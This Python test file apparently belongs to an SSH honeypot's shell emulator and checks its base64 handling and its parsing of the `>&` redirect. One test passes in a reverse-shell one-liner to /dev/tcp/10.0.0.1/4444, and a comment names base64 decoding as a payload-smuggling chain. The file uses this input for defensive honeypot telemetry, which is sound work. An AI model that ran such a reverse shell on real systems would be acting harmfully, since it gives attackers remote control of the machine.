import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from shared.response_engine import decide_response
from shared.filesystem import FakeFilesystem
from shared.shell import parse_args

fs = FakeFilesystem()


def run(cmd):
    return decide_response("ssh", "t1", cmd, {"args": parse_args(cmd)}, fs)


# base64 was a stub that always returned the literal placeholder text
# "REPLACE_BASE64" regardless of input -- neither encoding nor decoding
# ever actually worked, standalone or piped.
r = run("echo -n id | base64")
assert r.content.strip() == "aWQ=", r.content
print("✓ base64 actually encodes stdin")

r = run("echo aWQ= | base64 -d")
assert r.content.strip() == "id", r.content
print("✓ base64 -d actually decodes piped input (the common payload-smuggling chain)")

run("echo secret > /root/data.txt")
r = run("base64 /root/data.txt")
assert r.content.strip() == "c2VjcmV0Cg==", r.content
print("✓ base64 on a file operand works, same seam as the piped form")

r = run("echo not-valid-base64!!! | base64 -d")
assert r.status == "1" and "invalid" in r.content
print("✓ malformed base64 input fails closed instead of crashing")

# `>&` (bash's older, csh-compatible spelling of `&>`) was not recognised
# as an operator at all, so `bash -i >& /dev/tcp/HOST/PORT 0>&1` -- the
# classic reverse-shell one-liner -- silently swallowed the real target:
# `>` matched instead, leaving stdout_target == "&" and the actual
# /dev/tcp/... text folded into the command's own arguments.
r = run("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
assert r.redirect == "/dev/tcp/10.0.0.1/4444", r.redirect
print("✓ >& is recognised, so the reverse-shell target lands in telemetry as intel")

r = run("echo hi >& /tmp/both.log")
assert fs.read_content("/tmp/both.log") == "hi\n"
print("✓ >& merges stdout+stderr into the target, same as &>")

print("All base64/>&-redirect tests passed.")
